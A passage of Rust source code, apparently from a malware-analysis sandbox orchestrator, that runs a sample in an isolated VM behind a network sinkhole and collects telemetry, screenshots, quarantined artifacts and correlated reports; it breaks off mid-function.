use kinedex_analyzer::{
    AnalysisReport, PeMetadata, QuarantinedArtifact, analyze_telemetry, bytes_contain_ascii_ci,
    compute_suite_correlation, extract_static_indicators, extract_url_host, inspect_pe_bytes,
    is_benign_toolchain_url, render_defanged_iocs, render_html_report,
};
use kinedex_ecosystem::{
    AsphDexStaticSummary, BansheeSummary, VespDexBehaviorSummary, VespDexCaptureV1,
    build_vespdex_capture, discover_ecosystem_tools, generate_vespdex_behavior_report,
    inspect_vespdex_behavior_summary, run_asphdex_static_with_behavior, run_banshee_behavior,
    sanitize_case_id, serialize_vespdex_capture, validate_vespdex_capture,
};
use kinedex_network::{NetworkMode, SinkholeConfig, SinkholeHandle, start_sinkhole};
use kinedex_protocol::{
    EventKind, ExecutionPolicy, MAX_ARTIFACT_BYTES, MAX_ARTIFACTS_PER_RUN, MAX_BATCH_EVENTS,
    MAX_CONSOLE_BYTES_PER_RUN, MAX_CONSOLE_CHUNK_BYTES, MAX_SCREENSHOT_BYTES,
    MAX_SCREENSHOTS_PER_RUN, TelemetryEvent, TelemetrySource, WireMessage, decode_hex, encode_hex,
    encode_rgb24_bmp, read_frame, write_frame,
};
use kinedex_vm::{VmBackendKind, VmConfig, create_backend};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use thiserror::Error;
use time::OffsetDateTime;
use time::format_description::well_known::Rfc3339;
use tokio::io::BufReader;
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{broadcast, mpsc, watch};

#[derive(Debug, Error)]
pub enum OrchestratorError {
    #[error("sample file '{0}' could not be read: {1}")]
    SampleRead(PathBuf, std::io::Error),
    #[error("VM backend error: {0}")]
    Vm(#[from] kinedex_vm::VmError),
    #[error("network sinkhole error: {0}")]
    Network(#[from] kinedex_network::NetworkError),
    #[error("IPC listener error: {0}")]
    Ipc(std::io::Error),
    #[error("protocol error: {0}")]
    Protocol(#[from] kinedex_protocol::ProtocolError),
    #[error("ecosystem capture error: {0}")]
    Ecosystem(#[from] kinedex_ecosystem::EcosystemError),
    #[error("agent handshake timed out after {0}s")]
    AgentTimeout(u64),
    #[error("analysis cancelled by user")]
    Cancelled,
    #[error("output error: {0}")]
    Output(std::io::Error),
}

/// Recompute [`AnalysisReport::suite_correlation`] with full sibling tool telemetry context.
pub fn apply_suite_correlation_with_context(
    report: &mut AnalysisReport,
    sample_sha256: &str,
    vespdex_summary: Option<&VespDexBehaviorSummary>,
    banshee_summary: Option<&BansheeSummary>,
    banshee_behavior_mode: bool,
    asphdex_summary: Option<&AsphDexStaticSummary>,
) -> bool {
    if vespdex_summary.is_none() && banshee_summary.is_none() && asphdex_summary.is_none() {
        return false;
    }
    let asph_score = asphdex_summary
        .and_then(|s| s.score)
        .map(|v| v.min(u64::from(u32::MAX)) as u32);
    let asph_verdict = asphdex_summary.and_then(|s| s.verdict.clone());
    let asph_yara = asphdex_summary
        .map(|s| s.yara_hits.clone())
        .unwrap_or_default();
    let asph_coverage = asphdex_summary.and_then(|s| s.yara_coverage.clone());
    let asph_mitre = asphdex_summary
        .map(|s| s.mitre_techniques.clone())
        .unwrap_or_default();
    let asph_behavior_attached = asphdex_summary.is_some_and(|s| s.behavior_attached);
    let sha_verified =
        asphdex_summary.is_some_and(|s| s.sha256.eq_ignore_ascii_case(sample_sha256));
    let banshee_count = banshee_summary.map_or(0, |b| b.iocs.len());
    report.suite_correlation = Some(
        compute_suite_correlation(
            report.risk_score,
            asph_score,
            asph_verdict,
            asph_yara,
            banshee_count,
            sha_verified,
        )
        .with_asphdex_context(asph_coverage, asph_mitre)
        .with_ecosystem_telemetry(
            asph_behavior_attached,
            banshee_behavior_mode && banshee_summary.is_some(),
            vespdex_summary.map(|v| v.event_count),
            vespdex_summary.map(|v| v.unattributed_events),
        ),
    );
    true
}

/// Recompute [`AnalysisReport::suite_correlation`] when Banshee or AsphDex results are available.
/// Returns `true` if at least one sibling summary is present and correlation was updated.
pub fn apply_suite_correlation(
    report: &mut AnalysisReport,
    sample_sha256: &str,
    banshee_summary: Option<&BansheeSummary>,
    asphdex_summary: Option<&AsphDexStaticSummary>,
) -> bool {
    apply_suite_correlation_with_context(
        report,
        sample_sha256,
        None,
        banshee_summary,
        false,
        asphdex_summary,
    )
}

/// Serialize `kinedex-report.json` and render `report.html` for persistence.
pub fn format_report_files(
    report: &AnalysisReport,
    events: &[TelemetryEvent],
) -> Result<(String, String), OrchestratorError> {
    let updated_report = serde_json::to_string_pretty(report)
        .map_err(|e| OrchestratorError::Output(std::io::Error::other(e)))?;
    Ok((
        format!("{updated_report}\n"),
        render_html_report(report, events),
    ))
}

/// Write `kinedex-report.json` and `report.html` synchronously.
pub fn persist_report_files(
    report: &AnalysisReport,
    events: &[TelemetryEvent],
    report_json_path: &Path,
    html_report_path: &Path,
) -> Result<(), OrchestratorError> {
    let (json_text, html_text) = format_report_files(report, events)?;
    std::fs::write(report_json_path, json_text).map_err(OrchestratorError::Output)?;
    std::fs::write(html_report_path, html_text).map_err(OrchestratorError::Output)?;
    Ok(())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum AnalysisStage {
    HashingSample,
    RestoringSnapshot,
    StartingNetworkSink,
    StartingVm,
    WaitingForAgent,
    ExecutingSample,
    StoppingVm,
    ExportingCapture,
    Completed,
}

impl AnalysisStage {
    pub fn label(self) -> &'static str {
        match self {
            Self::HashingSample => "Örnek SHA-256 hesaplanıyor",
            Self::RestoringSnapshot => "Temiz VM snapshot geri yükleniyor",
            Self::StartingNetworkSink => "İzole ağ sinkhole başlatılıyor",
            Self::StartingVm => "VM başlatılıyor",
            Self::WaitingForAgent => "Guest ajanı bağlantısı bekleniyor",
            Self::ExecutingSample => "Örnek VM içinde çalıştırılıyor",
            Self::StoppingVm => "VM durduruluyor ve temizleniyor",
            Self::ExportingCapture => "VespDex v1 capture dışa aktarılıyor",
            Self::Completed => "Analiz tamamlandı",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalysisRequest {
    pub sample_path: PathBuf,
    pub case_id: Option<String>,
    pub backend: VmBackendKind,
    pub vm_config: VmConfig,
    pub network_mode: NetworkMode,
    pub agent_listen_addr: SocketAddr,
    pub agent_connect_timeout_secs: u64,
    pub execution_policy: ExecutionPolicy,
    pub output_dir: PathBuf,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub sinkhole_config: Option<SinkholeConfig>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub smart_idle_secs: Option<u64>,
    #[serde(default)]
    pub run_vespdex: bool,
    #[serde(default)]
    pub run_banshee: bool,
    #[serde(default)]
    pub run_asphdex_static: bool,
}

impl AnalysisRequest {
    pub fn dry_run_default(sample_path: PathBuf, output_dir: PathBuf) -> Self {
        Self {
            sample_path,
            case_id: None,
            backend: VmBackendKind::DryRun,
            vm_config: VmConfig::default(),
            network_mode: NetworkMode::HostOnlySinkhole,
            agent_listen_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            agent_connect_timeout_secs: 30,
            execution_policy: ExecutionPolicy {
                timeout_secs: 15,
                args: Vec::new(),
                capture_screenshots: true,
                collect_artifacts: true,
            },
            output_dir,
            sinkhole_config: None,
            smart_idle_secs: None,
            run_vespdex: false,
            run_banshee: false,
            run_asphdex_static: false,
        }
    }
}

/// Resolve Host sinkhole listeners from an explicit override or the Host adapter IP used for real VM runs.
pub fn resolve_sinkhole_config(
    req: &AnalysisRequest,
    pcap_path: Option<PathBuf>,
) -> SinkholeConfig {
    if let Some(mut cfg) = req.sinkhole_config.clone() {
        cfg.mode = req.network_mode;
        if pcap_path.is_some() {
            cfg.pcap_path = pcap_path;
        }
        return cfg;
    }
    if req.backend != VmBackendKind::DryRun
        && let std::net::IpAddr::V4(v4) = req.agent_listen_addr.ip()
        && !v4.is_loopback()
        && !v4.is_unspecified()
    {
        return SinkholeConfig {
            mode: req.network_mode,
            dns_bind_addr: SocketAddr::from((v4, 53)),
            http_bind_addr: SocketAddr::from((v4, 80)),
            tls_bind_addr: Some(SocketAddr::from((v4, 443))),
            dot_bind_addr: Some(SocketAddr::from((v4, 853))),
            udp_quic_bind_addr: Some(SocketAddr::from((v4, 443))),
            sinkhole_ip: v4,
            pcap_path,
        };
    }
    SinkholeConfig {
        mode: req.network_mode,
        pcap_path,
        ..Default::default()
    }
}

/// Derive effective per-session VM configuration, wiring safe QEMU usernet `guestfwd` channels.
pub fn resolve_vm_config_for_session(
    req: &AnalysisRequest,
    listen_addr: SocketAddr,
    sink: &SinkholeHandle,
) -> VmConfig {
    let mut cfg = req.vm_config.clone();
    if req.backend != VmBackendKind::Qemu {
        return cfg;
    }

    let guest_gateway = "10.0.2.2";
    let host_ip_for = |addr: SocketAddr| -> std::net::Ipv4Addr {
        match addr.ip() {
            std::net::IpAddr::V4(v4) if !v4.is_unspecified() => v4,
            _ => std::net::Ipv4Addr::LOCALHOST,
        }
    };

    let mut forwards = cfg.qemu_guest_forwards.clone();
    let mut push_unique = |rule: String| {
        if !forwards.iter().any(|existing| existing == &rule) {
            forwards.push(rule);
        }
    };

    let agent_host_ip = host_ip_for(listen_addr);
    push_unique(format!(
        "tcp:{guest_gateway}:9440-tcp:{agent_host_ip}:{}",
        listen_addr.port()
    ));

    if let Some(http_addr) = sink.http_addr {
        let http_host_ip = host_ip_for(http_addr);
        push_unique(format!(
            "tcp:{guest_gateway}:80-tcp:{http_host_ip}:{}",
            http_addr.port()
        ));
    }
    if let Some(tls_addr) = sink.tls_addr {
        let tls_host_ip = host_ip_for(tls_addr);
        push_unique(format!(
            "tcp:{guest_gateway}:443-tcp:{tls_host_ip}:{}",
            tls_addr.port()
        ));
    }

    cfg.qemu_guest_forwards = forwards;
    cfg
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalysisOutcome {
    pub case_id: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub event_count: usize,
    pub capture_path: PathBuf,
    pub html_report_path: PathBuf,
    pub report_json_path: PathBuf,
    pub vespdex_behavior_path: Option<PathBuf>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vespdex_summary: Option<VespDexBehaviorSummary>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub banshee_iocs_path: Option<PathBuf>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub banshee_summary: Option<BansheeSummary>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub asphdex_static_path: Option<PathBuf>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub asphdex_summary: Option<AsphDexStaticSummary>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pcap_path: Option<PathBuf>,
    #[serde(default)]
    pub screenshots: Vec<PathBuf>,
    #[serde(default)]
    pub quarantined_artifacts: Vec<QuarantinedArtifact>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub console_log_path: Option<PathBuf>,
    pub capture: VespDexCaptureV1,
    pub report: AnalysisReport,
    pub timed_out: bool,
    pub exit_code: Option<i32>,
}

/// Live events emitted to GUI/CLI subscribers during an analysis run.
#[derive(Debug, Clone)]
pub enum OrchestratorEvent {
    StageChanged(AnalysisStage),
    SampleHashed {
        case_id: String,
        sha256: String,
        size_bytes: usize,
        static_pe: Box<PeMetadata>,
    },
    AgentConnected {
        hostname: String,
        os_arch: String,
    },
    TelemetryReceived(TelemetryEvent),
    Completed(Box<AnalysisOutcome>),
    Cancelled,
    Failed(String),
}

/// Handle used by GUI/CLI callers to request graceful analysis cancellation.
#[derive(Debug, Clone)]
pub struct CancellationHandle {
    tx: watch::Sender<bool>,
}

impl CancellationHandle {
    pub fn cancel(&self) {
        let _ = self.tx.send(true);
    }
}

pub fn cancellation_pair() -> (CancellationHandle, watch::Receiver<bool>) {
    let (tx, rx) = watch::channel(false);
    (CancellationHandle { tx }, rx)
}

fn is_cancelled(cancel_rx: &Option<watch::Receiver<bool>>) -> bool {
    cancel_rx.as_ref().is_some_and(|rx| *rx.borrow())
}

async fn wait_cancelled(cancel_rx: &mut Option<watch::Receiver<bool>>) {
    let Some(rx) = cancel_rx.as_mut() else {
        std::future::pending::<()>().await;
        return;
    };
    loop {
        if *rx.borrow() {
            return;
        }
        if rx.changed().await.is_err() {
            std::future::pending::<()>().await;
            return;
        }
    }
}

pub struct Orchestrator;

fn emit_event(live_tx: &Option<broadcast::Sender<OrchestratorEvent>>, ev: OrchestratorEvent) {
    if let Some(tx) = live_tx {
        let _ = tx.send(ev);
    }
}

impl Orchestrator {
    pub async fn run(
        req: AnalysisRequest,
        live_tx: Option<broadcast::Sender<OrchestratorEvent>>,
    ) -> Result<AnalysisOutcome, OrchestratorError> {
        Self::run_cancellable(req, live_tx, None).await
    }

    pub async fn run_cancellable(
        req: AnalysisRequest,
        live_tx: Option<broadcast::Sender<OrchestratorEvent>>,
        mut cancel_rx: Option<watch::Receiver<bool>>,
    ) -> Result<AnalysisOutcome, OrchestratorError> {
        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::HashingSample),
        );
        let sample_bytes = tokio::fs::read(&req.sample_path)
            .await
            .map_err(|e| OrchestratorError::SampleRead(req.sample_path.clone(), e))?;
        let sample_sha256 = compute_sha256_hex(&sample_bytes);
        let case_id = req
            .case_id
            .clone()
            .unwrap_or_else(|| sanitize_case_id(&format!("kinedex-{}", &sample_sha256[..12])));
        let file_name = req
            .sample_path
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("sample.bin")
            .to_string();

        let static_pe = inspect_pe_bytes(&sample_bytes);
        emit_event(
            &live_tx,
            OrchestratorEvent::SampleHashed {
                case_id: case_id.clone(),
                sha256: sample_sha256.clone(),
                size_bytes: sample_bytes.len(),
                static_pe: Box::new(static_pe),
            },
        );

        if is_cancelled(&cancel_rx) {
            emit_event(&live_tx, OrchestratorEvent::Cancelled);
            return Err(OrchestratorError::Cancelled);
        }

        let backend = create_backend(req.backend);
        if req.vm_config.restore_before_run {
            emit_event(
                &live_tx,
                OrchestratorEvent::StageChanged(AnalysisStage::RestoringSnapshot),
            );
            backend.restore_snapshot(&req.vm_config).await?;
        }

        if is_cancelled(&cancel_rx) {
            emit_event(&live_tx, OrchestratorEvent::Cancelled);
            return Err(OrchestratorError::Cancelled);
        }

        let run_dir = req.output_dir.join(&case_id);
        prepare_clean_run_dir(&run_dir).await?;

        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::StartingNetworkSink),
        );
        let (sink_tx, mut sink_rx) = mpsc::channel::<TelemetryEvent>(512);
        let desired_pcap =
            (req.network_mode != NetworkMode::Disabled).then(|| run_dir.join("network.pcap"));
        let sink_handle =
            start_sinkhole(resolve_sinkhole_config(&req, desired_pcap), sink_tx).await?;
        let pcap_path = sink_handle.pcap_path.clone();

        let listener = match TcpListener::bind(req.agent_listen_addr).await {
            Ok(l) => l,
            Err(err) => {
                sink_handle.shutdown();
                return Err(OrchestratorError::Ipc(err));
            }
        };
        let listen_addr = match listener.local_addr() {
            Ok(a) => a,
            Err(err) => {
                sink_handle.shutdown();
                return Err(OrchestratorError::Ipc(err));
            }
        };

        let effective_vm_config = resolve_vm_config_for_session(&req, listen_addr, &sink_handle);

        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::StartingVm),
        );
        if let Err(err) = backend.start(&effective_vm_config).await {
            sink_handle.shutdown();
            let _ = backend.stop(&effective_vm_config).await;
            if effective_vm_config.revert_after_run {
                let _ = backend.restore_snapshot(&effective_vm_config).await;
            }
            return Err(err.into());
        }

        // In DryRun mode, spawn an in-memory simulated Guest Agent that speaks the exact WireMessage IPC protocol.
        if req.backend == VmBackendKind::DryRun {
            let dns_target = sink_handle.dns_addr;
            let http_target = sink_handle.http_addr;
            tokio::spawn(async move {
                let _ = run_simulated_guest(listen_addr, dns_target, http_target).await;
            });
        }

        let exec_result = run_session_with_cleanup(
            &listener,
            &req,
            &run_dir,
            &case_id,
            &file_name,
            &sample_sha256,
            &sample_bytes,
            &mut sink_rx,
            &live_tx,
            &mut cancel_rx,
        )
        .await;

        // Always stop VM & revert snapshot even if execution failed, timed out, or was cancelled.
        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::StoppingVm),
        );
        sink_handle.shutdown();
        let _ = backend.stop(&effective_vm_config).await;
        if effective_vm_config.revert_after_run {
            let _ = backend.restore_snapshot(&effective_vm_config).await;
        }

        let SessionResult {
            events,
            screenshots,
            quarantined_artifacts,
            console_lines,
            timed_out,
            exit_code,
        } = match exec_result {
            Ok(res) => res,
            Err(OrchestratorError::Cancelled) => {
                emit_event(&live_tx, OrchestratorEvent::Cancelled);
                return Err(OrchestratorError::Cancelled);
            }
            Err(err) => {
                emit_event(&live_tx, OrchestratorEvent::Failed(err.to_string()));
                return Err(err);
            }
        };

        let console_log_path = if console_lines.is_empty() {
            None
        } else {
            let path = run_dir.join("console-output.log");
            let body = console_lines.join("\n") + "\n";
            tokio::fs::write(&path, body)
                .await
                .map_err(OrchestratorError::Output)?;
            Some(path)
        };

        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::ExportingCapture),
        );
        let source_label = format!("kinedex-{}", req.backend.slug());
        let capture = build_vespdex_capture(&case_id, &sample_sha256, &source_label, &events)?;
        let mut report = analyze_telemetry(&case_id, &sample_sha256, &sample_bytes, &events);
        report.screenshots = screenshots
            .iter()
            .filter_map(|p| {
                p.file_name()
                    .and_then(|n| n.to_str())
                    .map(|n| format!("screenshots/{n}"))
            })
            .collect();
        if !quarantined_artifacts.is_empty() {
            let art_dir = run_dir.join("artifacts");
            tokio::fs::create_dir_all(&art_dir)
                .await
                .map_err(OrchestratorError::Output)?;
            let manifest = serde_json::to_string_pretty(&quarantined_artifacts)
                .map_err(|e| OrchestratorError::Output(std::io::Error::other(e)))?;
            tokio::fs::write(art_dir.join("manifest.json"), format!("{manifest}\n"))
                .await
                .map_err(OrchestratorError::Output)?;
        }
        report.attach_quarantined_artifacts(quarantined_artifacts.clone());
        report.console_preview = console_lines.iter().take(32).cloned().collect();

        let capture_path = run_dir.join("capture.json");
        let serialized_capture = serialize_vespdex_capture(&capture)?;
        tokio::fs::write(&capture_path, serialized_capture)
            .await
            .map_err(OrchestratorError::Output)?;

        let report_json_path = run_dir.join("kinedex-report.json");
        let serialized_report = serde_json::to_string_pretty(&report)
            .map_err(|e| OrchestratorError::Output(std::io::Error::other(e)))?;
        tokio::fs::write(&report_json_path, format!("{serialized_report}\n"))
            .await
            .map_err(OrchestratorError::Output)?;

        let html_report_path = run_dir.join("report.html");
        let html = render_html_report(&report, &events);
        tokio::fs::write(&html_report_path, html)
            .await
            .map_err(OrchestratorError::Output)?;

        let (vespdex_behavior_path, vespdex_summary) = if req.run_vespdex || req.run_banshee {
            let cap = capture_path.clone();
            let beh_out = run_dir.join("behavior.json");
            match tokio::task::spawn_blocking(move || {
                let path = generate_vespdex_behavior_report(&cap, &beh_out)?;
                let summary = inspect_vespdex_behavior_summary(&path).ok();
                Ok::<_, std::io::Error>((path, summary))
            })
            .await
            {
                Ok(Ok((p, vsum))) => (Some(p), vsum),
                Ok(Err(err)) => {
                    tracing::warn!("VespDex behavior generation failed: {err}");
                    (None, None)
                }
                Err(err) => {
                    tracing::warn!("VespDex worker join failed: {err}");
                    (None, None)
                }
            }
        } else {
            (None, None)
        };

        let (banshee_iocs_path, banshee_summary, banshee_behavior_mode) = if req.run_banshee {
            if let Some(beh) = &vespdex_behavior_path {
                let beh_in = beh.clone();
                let ioc_out = run_dir.join("banshee-iocs.json");
                match tokio::task::spawn_blocking(move || {
                    let tools = discover_ecosystem_tools();
                    let summary = run_banshee_behavior(&beh_in, &ioc_out)?;
                    Ok::<_, std::io::Error>((summary, tools.banshee_supports_behavior))
                })
                .await
                {
                    Ok(Ok((summary, mode))) => {
                        (Some(run_dir.join("banshee-iocs.json")), Some(summary), mode)
                    }
                    Ok(Err(err)) => {
                        tracing::warn!("Banshee IOC extraction failed: {err}");
                        (None, None, false)
                    }
                    Err(err) => {
                        tracing::warn!("Banshee worker join failed: {err}");
                        (None, None, false)
                    }
                }
            } else {
                (None, None, false)
            }
        } else {
            (None, None, false)
        };

        let (asphdex_static_path, asphdex_summary) = if req.run_asphdex_static {
            let sample = req.sample_path.clone();
            let asph_out = run_dir.join("asphdex-static.json");
            let behavior_ref = vespdex_behavior_path.clone();
            match tokio::task::spawn_blocking(move || {
                run_asphdex_static_with_behavior(&sample, &asph_out, behavior_ref.as_deref())
            })
            .await
            {
                Ok(Ok(summary)) => (Some(run_dir.join("asphdex-static.json")), Some(summary)),
                Ok(Err(err)) => {
                    tracing::warn!("AsphDex static correlation failed: {err}");
                    (None, None)
                }
                Err(err) => {
                    tracing::warn!("AsphDex worker join failed: {err}");
                    (None, None)
                }
            }
        } else {
            (None, None)
        };

        if apply_suite_correlation_with_context(
            &mut report,
            &sample_sha256,
            vespdex_summary.as_ref(),
            banshee_summary.as_ref(),
            banshee_behavior_mode,
            asphdex_summary.as_ref(),
        ) {
            let (updated_report, html_report) = format_report_files(&report, &events)?;
            tokio::fs::write(&report_json_path, updated_report)
                .await
                .map_err(OrchestratorError::Output)?;
            tokio::fs::write(&html_report_path, html_report)
                .await
                .map_err(OrchestratorError::Output)?;
        }

        let defanged_path = run_dir.join("iocs-defanged.txt");
        tokio::fs::write(&defanged_path, render_defanged_iocs(&report))
            .await
            .map_err(OrchestratorError::Output)?;

        let outcome = AnalysisOutcome {
            case_id,
            sample_sha256,
            sample_size_bytes: sample_bytes.len(),
            event_count: capture.events.len(),
            capture_path,
            html_report_path,
            report_json_path,
            vespdex_behavior_path,
            vespdex_summary,
            banshee_iocs_path,
            banshee_summary,
            asphdex_static_path,
            asphdex_summary,
            pcap_path: pcap_path.filter(|p| p.is_file()),
            screenshots,
            quarantined_artifacts,
            console_log_path,
            capture,
            report,
            timed_out,
            exit_code,
        };

        emit_event(
            &live_tx,
            OrchestratorEvent::StageChanged(AnalysisStage::Completed),
        );
        emit_event(
            &live_tx,
            OrchestratorEvent::Completed(Box::new(outcome.clone())),
        );
        Ok(outcome)
    }
}

struct SessionResult {
    events: Vec<TelemetryEvent>,
    screenshots: Vec<PathBuf>,
    quarantined_artifacts: Vec<QuarantinedArtifact>,
    console_lines: Vec<String>,
    timed_out: bool,
    exit_code: Option<i32>,
}

async fn prepare_clean_run_dir(run_dir: &Path) -> Result<(), OrchestratorError> {
    tokio::fs::create_dir_all(run_dir)
        .await
        .map_err(OrchestratorError::Output)?;
    for subdir in ["screenshots", "artifacts"] {
        let p = run_dir.join(subdir);
        if p.exists() {
            let _ = tokio::fs::remove_dir_all(&p).await;
        }
    }
    for file in [
        "console-output.log",
        "network.pcap",
        "behavior.json",
        "banshee-iocs.json",
        "asphdex-static.json",
        "iocs-defanged.txt",
        "capture.json",
        "kinedex-report.json",
        "report.html",
    ] {
        let p = run_dir.join(file);
        if p.is_file() {
            let _ = tokio::fs::remove_file(&p).await;
        }
    }
    Ok(())
}

/// Replay and analyze a saved `capture.json` or VespDex v1 behavior report offline without starting a VM.
pub fn replay_capture_file(
    capture_path: &Path,
    output_dir: Option<&Path>,
    case_id_override: Option<&str>,
) -> Result<AnalysisReport, OrchestratorError> {
    let raw = std::fs::read_to_string(capture_path)
        .map_err(|e| OrchestratorError::SampleRead(capture_path.to_path_buf(), e))?;
    let capture: VespDexCaptureV1 =
        serde_json::from_str(&raw).map_err(kinedex_ecosystem::EcosystemError::Serialization)?;
    validate_vespdex_capture(&capture)?;

    let case_id = case_id_override
        .map(sanitize_case_id)
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| sanitize_case_id(&capture.case_id));
    let events: Vec<TelemetryEvent> = capture
        .events
        .iter()
        .map(|ev| TelemetryEvent {
            timestamp: ev.timestamp.clone(),
            kind: ev.kind,
            detail: ev.detail.clone(),
            origin: TelemetrySource::GuestAgent,
            process_guid: ev.process_guid.clone(),
            parent_process_guid: ev.parent_process_guid.clone(),
            pid: None,
            ppid: None,
        })
        .collect();

    let report = analyze_telemetry(&case_id, &capture.sample_sha256, &[], &events);
    if let Some(dest) = output_dir {
        std::fs::create_dir_all(dest).map_err(OrchestratorError::Output)?;
        let json_path = dest.join("kinedex-report.json");
        let html_path = dest.join("report.html");
        persist_report_files(&report, &events, &json_path, &html_path)
            .map_err(|e| OrchestratorError::Output(std::io::Error::other(e.to_string())))?;
    }
    Ok(report)
}

#[allow(clippy::too_many_arguments)]
async fn run_session_with_cleanup(
    listener: &TcpListener,
    req: &AnalysisRequest,
    run_dir: &Path,
    case_id: &str,
    file_name: &str,
    sample_sha256: &str,
    sample_bytes: &[u8],
    sink_rx: &mut mpsc::Receiver<TelemetryEvent>,
    live_tx: &Option<broadcast::Sender<OrchestratorEvent>>,
    cancel_rx: &mut Option<watch::Receiver<bool>>,
) -> Result<SessionResult, OrchestratorError> {
    emit_event(
        live_tx,
        OrchestratorEvent::StageChanged(AnalysisStage::WaitingForAgent),
    );

    let accept_dur = std::time::Duration::from_secs(req.agent_connect_timeout_secs);
    let stream = tokio::select! {
        _ = wait_cancelled(cancel_rx) => return Err(OrchestratorError::Cancelled),
        res = tokio::time::timeout(accept_dur, listener.accept()) => {
            res.map_err(|_| OrchestratorError::AgentTimeout(req.agent_connect_timeout_secs))?
                .map_err(OrchestratorError::Ipc)?
                .0
        }
    };

    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    let hello = tokio::select! {
        _ = wait_cancelled(cancel_rx) => return Err(OrchestratorError::Cancelled),
        res = tokio::time::timeout(accept_dur, read_frame(&mut reader)) => {
            res.map_err(|_| OrchestratorError::AgentTimeout(req.agent_connect_timeout_secs))??
        }
    };
    if let WireMessage::AgentHello {
        hostname, os_arch, ..
    } = hello
    {
        emit_event(
            live_tx,
            OrchestratorEvent::AgentConnected { hostname, os_arch },
        );
    }

    write_frame(
        &mut write_half,
        &WireMessage::HostAck {
            case_id: case_id.to_string(),
        },
    )
    .await?;

    emit_event(
        live_tx,
        OrchestratorEvent::StageChanged(AnalysisStage::ExecutingSample),
    );
    write_frame(
        &mut write_half,
        &WireMessage::ExecuteSample {
            case_id: case_id.to_string(),
            file_name: file_name.to_string(),
            sample_sha256: sample_sha256.to_string(),
            payload_hex: encode_hex(sample_bytes),
            policy: req.execution_policy.clone(),
        },
    )
    .await?;

    let mut collected = Vec::new();
    let mut screenshots = Vec::new();
    let mut quarantined: Vec<QuarantinedArtifact> = Vec::new();
    let mut console_lines = Vec::new();
    let mut console_bytes = 0usize;
    let mut timed_out = false;
    let mut exit_code = None;
    let deadline = tokio::time::Instant::now()
        + std::time::Duration::from_secs(req.execution_policy.timeout_secs.saturating_add(5));
    let smart_idle = req
        .smart_idle_secs
        .filter(|&s| s > 0)
        .map(std::time::Duration::from_secs);
    let mut last_activity = tokio::time::Instant::now();
    let mut saw_runtime_telemetry = false;

    loop {
        let idle_deadline = smart_idle
            .filter(|_| saw_runtime_telemetry)
            .map(|dur| last_activity + dur);
        tokio::select! {
            _ = wait_cancelled(cancel_rx) => {
                let _ = write_frame(&mut write_half, &WireMessage::TerminateExecution).await;
                return Err(OrchestratorError::Cancelled);
            }
            _ = tokio::time::sleep_until(deadline) => {
                timed_out = true;
                let _ = write_frame(&mut write_half, &WireMessage::TerminateExecution).await;
                break;
            }
            _ = async {
                match idle_deadline {
                    Some(ts) => tokio::time::sleep_until(ts).await,
                    None => std::future::pending::<()>().await,
                }
            } => {
                let _ = write_frame(&mut write_half, &WireMessage::TerminateExecution).await;
                break;
            }
            maybe_sink = sink_rx.recv() => {
                if let Some(ev) = maybe_sink {
                    saw_runtime_telemetry = true;
                    last_activity = tokio::time::Instant::now();
                    emit_event(live_tx, OrchestratorEvent::TelemetryReceived(ev.clone()));
                    collected.push(ev);
                }
            }
            frame_res = read_frame(&mut reader) => {
                match frame_res {
                    Ok(WireMessage::TelemetryBatch { events }) => {
                        if !events.is_empty() {
                            saw_runtime_telemetry = true;
                            last_activity = tokio::time::Instant::now();
                        }
                        for ev in events.into_iter().take(MAX_BATCH_EVENTS) {
                            emit_event(live_tx, OrchestratorEvent::TelemetryReceived(ev.clone()));
                            collected.push(ev);
                        }
                    }
                    Ok(WireMessage::ScreenshotFrame { data_hex, .. }) => {
                        if req.execution_policy.capture_screenshots
                            && screenshots.len() < MAX_SCREENSHOTS_PER_RUN
                            && data_hex.len() <= MAX_SCREENSHOT_BYTES * 2
                            && let Ok(bytes) = decode_hex(&data_hex)
                            && bytes.len() <= MAX_SCREENSHOT_BYTES
                        {
                            let dir = run_dir.join("screenshots");
                            if tokio::fs::create_dir_all(&dir).await.is_ok() {
                                let idx = screenshots.len() + 1;
                                let path = dir.join(format!("frame_{idx:03}.bmp"));
                                if tokio::fs::write(&path, bytes).await.is_ok() {
                                    screenshots.push(path);
                                }
                            }
                        }
                    }
                    Ok(WireMessage::DroppedArtifact {
                        file_name,
                        guest_path,
                        sha256,
                        size_bytes: _,
                        data_hex,
                    }) => {
                        if req.execution_policy.collect_artifacts
                            && quarantined.len() < MAX_ARTIFACTS_PER_RUN
                            && data_hex.len() <= MAX_ARTIFACT_BYTES * 2
                            && let Ok(bytes) = decode_hex(&data_hex)
                            && !bytes.is_empty()
                            && bytes.len() <= MAX_ARTIFACT_BYTES
                        {
                            let actual_sha = compute_sha256_hex(&bytes);
                            if actual_sha.eq_ignore_ascii_case(&sha256)
                                && !quarantined
                                    .iter()
                                    .any(|q| q.sha256.eq_ignore_ascii_case(&actual_sha))
                            {
